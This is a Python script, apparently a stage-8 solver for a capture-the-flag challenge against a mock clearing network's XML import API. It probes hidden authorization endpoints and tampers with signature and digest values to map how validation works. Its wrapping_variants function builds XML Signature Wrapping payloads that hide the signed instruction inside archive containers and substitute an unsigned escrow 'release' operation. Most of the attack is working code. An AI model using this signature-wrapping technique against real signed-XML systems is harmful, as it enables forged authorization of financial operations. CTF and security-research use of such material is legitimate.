#!/usr/bin/env python3
"""Meridian Clearing Network, CTF365 — evidence-driven stage 8.

Uses the published challenge document, probes for *separate* historic-authorization
routes, tests other published batch documents, and distinguishes signature errors
from historic-authorization errors. Avoids repeating the stage3/4 tag guessing.

Python 3 standard library only. Sends bounded requests to the specified CTF host.
No commit requests are sent; any reconciliation token is only recorded for analysis.
"""

import argparse
import datetime as dt
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import zipfile
from pathlib import Path
import xml.etree.ElementTree as ET

FLAG_RE = re.compile(r"CTF365\{[^}\r\n]{1,400}\}", re.I)
DOC = '/api/documents/CLR-2610-071.xml'
RECON = '/api/imports/reconcile'
COMMIT = '/api/imports/commit'
SIGNATURE_RE = re.compile(rb'<ds:SignatureValue>(.*?)</ds:SignatureValue>', re.S)
DIGEST_RE = re.compile(rb'<ds:DigestValue>(.*?)</ds:DigestValue>', re.S)
SIGNED_RE = re.compile(rb'<m:Instruction\s+Id="INST-071-A">.*?</m:Instruction>', re.S)


class Client:
    def __init__(self, base, delay=2.1, timeout=14):
        self.base = base.rstrip('/')
        self.delay = delay
        self.timeout = timeout
        self.last = 0.0
        self.trace = []
        self.payloads = {}
        self.flags = set()
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

    def send(self, name, method, path, body=None, headers=None):
        remaining = self.delay-(time.monotonic()-self.last)
        if remaining > 0: time.sleep(remaining)
        hdrs = {'User-Agent':'CTF365-Meridian-Stage8/1.0', 'Accept':'application/json, application/xml, text/plain, */*'}
        if body is not None: hdrs['Content-Type'] = 'application/xml'
        if headers: hdrs.update(headers)
        req = urllib.request.Request(self.base+path, data=body, method=method, headers=hdrs)
        for attempt in range(3):
            self.last=time.monotonic()
            try:
                with self.opener.open(req,timeout=self.timeout) as resp:
                    status, raw = resp.status, resp.read(512_000)
                    res_headers = dict(resp.headers)
            except urllib.error.HTTPError as ex:
                status, raw = ex.code, ex.read(512_000)
                res_headers = dict(ex.headers or {})
            except Exception as ex:
                status, raw, res_headers = -1, f'{type(ex).__name__}: {ex}'.encode(), {}
            if status != 429 or attempt == 2: break
            wait = 6.0
            try: wait = max(6.0, min(30.0, float(res_headers.get('Retry-After','6'))))
            except Exception: pass
            print(f'  HTTP 429 -> retry after {wait:.0f} seconds')
            time.sleep(wait)
        result=raw.decode('utf-8','replace')
        try: obj=json.loads(result)
        except Exception: obj={}
        detail = obj.get('detail') or obj.get('error') or obj.get('message') or result
        detail = str(detail).replace('\r',' ').replace('\n',' ')
        print(f'[{status:>3}] {name:37} {detail[:145]}')
        rec={'name':name,'method':method,'path':path,'status':status,
             'response':result,'response_headers':res_headers,
             'time':dt.datetime.now(dt.timezone.utc).isoformat()}
        self.trace.append(rec)
        if body is not None: self.payloads[name]=body
        for f in FLAG_RE.findall(result):
            if f not in self.flags: print('\n*** FLAG FOUND:', f, '***\n')
            self.flags.add(f)
        return rec,obj

    def record_token(self, label, obj):
        token=obj.get('reconciliation_token')
        if isinstance(token,str) and token:
            print('*** Reconciliation token returned for', label,
                  '(NOT committed; token stored in trace.json) ***')
            return True
        return False

    def save(self, output, notes):
        with zipfile.ZipFile(output, 'w', compression=zipfile.ZIP_DEFLATED) as z:
            z.writestr('trace.json', json.dumps(self.trace,ensure_ascii=False,indent=2))
            z.writestr('summary.txt','\n'.join(notes)+'\n')
            for k,v in self.payloads.items():z.writestr('payloads/'+k+'.xml',v)
        print('\nZIP:',Path(output).resolve())
        if self.flags:
            print('FLAGS:',', '.join(sorted(self.flags)))
        else:
            print('Flag not found. Attach the ZIP archive in chat.')


def xml_valid(payload):
    # Python's built-in ElementTree deliberately does not resolve DTD entities.
    # Replace the known entity for syntactic sanity check only.
    try:
        ET.fromstring(payload.replace(b'&footer;',b'Meridian footer'))
        return True
    except ET.ParseError as exc:
        print('  Skipped malformed XML:',str(exc))
        return False


def change_signature(xml, regex):
    match=regex.search(xml)
    if match is None or not match.group(1):
        raise ValueError('Signature markup does not match the published specimen')
    value=match.group(1)
    replacement=(b'A' if value[:1]!=b'A' else b'B')+value[1:]
    return xml[:match.start(1)] + replacement + xml[match.end(1):]


def wrapping_variants(xml):
    """New structural XSW layouts (not the simple Extensions/Archive from stage3)."""
    m=SIGNED_RE.search(xml)
    if not m: return {}
    signed=m.group(0)
    block=b'<m:Operations>'+signed+b'</m:Operations>'
    if block not in xml or b'<m:Extensions/>' not in xml: return {}
    active=(b'<m:Instruction Id="INST-071-POST"><m:Batch>CLR-2610-071</m:Batch>'
            b'<m:Account>ESCROW-AUDIT-71</m:Account><m:Operation>release</m:Operation>'
            b'<m:Amount>0.00</m:Amount><m:Currency>PLN</m:Currency></m:Instruction>')
    payload=xml.replace(block,b'<m:Operations>'+active+b'</m:Operations>',1)
    archive_contexts={
      'archive_nested_operations':b'<m:Archive><m:Operations>'+signed+b'</m:Operations></m:Archive>',
      'archive_replay_operations':b'<m:ArchiveReplay><m:Operations>'+signed+b'</m:Operations></m:ArchiveReplay>',
      'signed_records_operations':b'<m:SignedRecords><m:Operations>'+signed+b'</m:Operations></m:SignedRecords>',
      'archive_authorizations_operations':b'<m:HistoricAuthorizations><m:Operations>'+signed+b'</m:Operations></m:HistoricAuthorizations>',
    }
    out={}
    for key,wr in archive_contexts.items():
        candidate=payload.replace(b'<m:Extensions/>',b'<m:Extensions>'+wr+b'</m:Extensions>',1)
        if candidate.count(signed)==1 and xml_valid(candidate):out[key]=candidate
    return out


def main():
    p=argparse.ArgumentParser(description='CTF365 Meridian — new route/document + signature diagnostics')
    p.add_argument('host',nargs='?',default='89.108.127.99')
    p.add_argument('port',nargs='?',default=8097,type=int)
    p.add_argument('--delay',type=float,default=2.1,help='seconds between HTTP requests')
    p.add_argument('--output',default='meridian_stage8_real_dump.zip')
    p.add_argument('--skip-wrapping',action='store_true',help='Only inspect endpoints and signature-validation order')
    args=p.parse_args()
    if not re.fullmatch(r'[A-Za-z0-9.-]+',args.host) or not 1<=args.port<=65535 or not 0<=args.delay<=20:
        p.error('Invalid host, port or delay')
    c=Client(f'http://{args.host}:{args.port}', args.delay)
    notes=['Meridian stage 8: different approach from stage 3-7.',
           'Tests archive/authorization endpoint existence, published signed records,',
           'signature-checking order, and nested operations layouts; never sends COMMIT.']
    print('Meridian stage 8 / target',c.base)
    original, _=c.send('published_signed_doc','GET',DOC)
    if original['status']!=200 or b'<ds:SignatureValue>' not in original['response'].encode():
        notes.append('Could not retrieve signed source document; no POSTs sent.')
        c.save(args.output,notes)
        return
    xml=original['response'].encode('utf-8')
    print('\n[1] Check for SEPARATE authorization/archive endpoints (OPTIONS only)')
    endpoints=[
        '/api/imports/authorize',
        '/api/imports/authorization',
        '/api/imports/history',
        '/api/imports/replay',
        '/api/authorizations',
        '/api/authorizations/CLR-2610-071',
        '/api/archive/CLR-2610-071',
        '/api/archives/CLR-2610-071',
    ]
    # Known Flask endpoint as a control: OPTIONS should show its Allow header.
    control,_=c.send('options_known_reconcile','OPTIONS',RECON)
    notes.append('Known-route OPTIONS: '+str(control['status'])+' Allow='+repr(control['response_headers'].get('Allow','?')))
    existing=[]
    for i,ep in enumerate(endpoints):
        row,_=c.send(f'options_route_{i}','OPTIONS',ep)
        if row['status'] not in (404,429,-1):
            allow=row['response_headers'].get('Allow','?')
            existing.append((ep,row['status'],allow))
            print('  POSSIBLE ROUTE:',ep,'Allow:',allow)
            if 'GET' in [part.strip().upper() for part in allow.split(',')]:
                c.send(f'get_discovered_route_{i}','GET',ep)
    if existing:
        notes.append('Non-404 authorization endpoints: '+repr(existing))
    else:
        notes.append('No separate route found among eight targeted candidates.')
    print('\n[2] Check whether other existing settlement batches have signed documents')
    batch_docs=[]
    for bid in ('CLR-2610-068','CLR-2610-062','CLR-2610-058'):
        row,_=c.send('document_'+bid,'GET','/api/documents/'+bid+'.xml')
        if row['status']==200 and b'<ds:Signature>' in row['response'].encode():
            batch_docs.append(bid)
            print('  SIGNED DOCUMENT:',bid)
    notes.append('Additional signed documents: '+repr(batch_docs))
    print('\n[3] Signature validation order: original vs modified signature & digest')
    cases={
        'signature_original':xml,
        'signature_bad_value':change_signature(xml,SIGNATURE_RE),
        'signature_bad_digest':change_signature(xml,DIGEST_RE),
    }
    for label,body in cases.items():
        if not xml_valid(body):continue
        row,obj=c.send(label,'POST',RECON,body)
        if c.record_token(label,obj):
            notes.append('A valid reconciliation token was issued for '+label)
    if not args.skip_wrapping:
        print('\n[4] Check archived OPERATIONS containers (not previously tested)')
        for label,body in wrapping_variants(xml).items():
            row,obj=c.send(label,'POST',RECON,body)
            if c.record_token(label,obj):
                notes.append('A valid reconciliation token was issued for '+label)
    else:
        print('Skipping wrapping variants (as requested).')
    # Summary with grouped errors helps spot a real transition quickly.
    statuses={}
    for e in c.trace:
        if e['method']!='POST':continue
        try: j=json.loads(e['response'])
        except Exception: j={}
        summary=(e['status'], j.get('detail',''), j.get('error',''))
        statuses.setdefault(str(summary),[]).append(e['name'])
    print('\n[5] Distinct responses:')
    for summary,names in statuses.items():
        print(' ',summary,'=>',', '.join(names))
    notes.extend(summary+' => '+', '.join(names) for summary,names in statuses.items())
    c.save(args.output,notes)

if __name__=='__main__':
    try: main()
    except KeyboardInterrupt:
        print('\nInterrupted by user')
        sys.exit(130)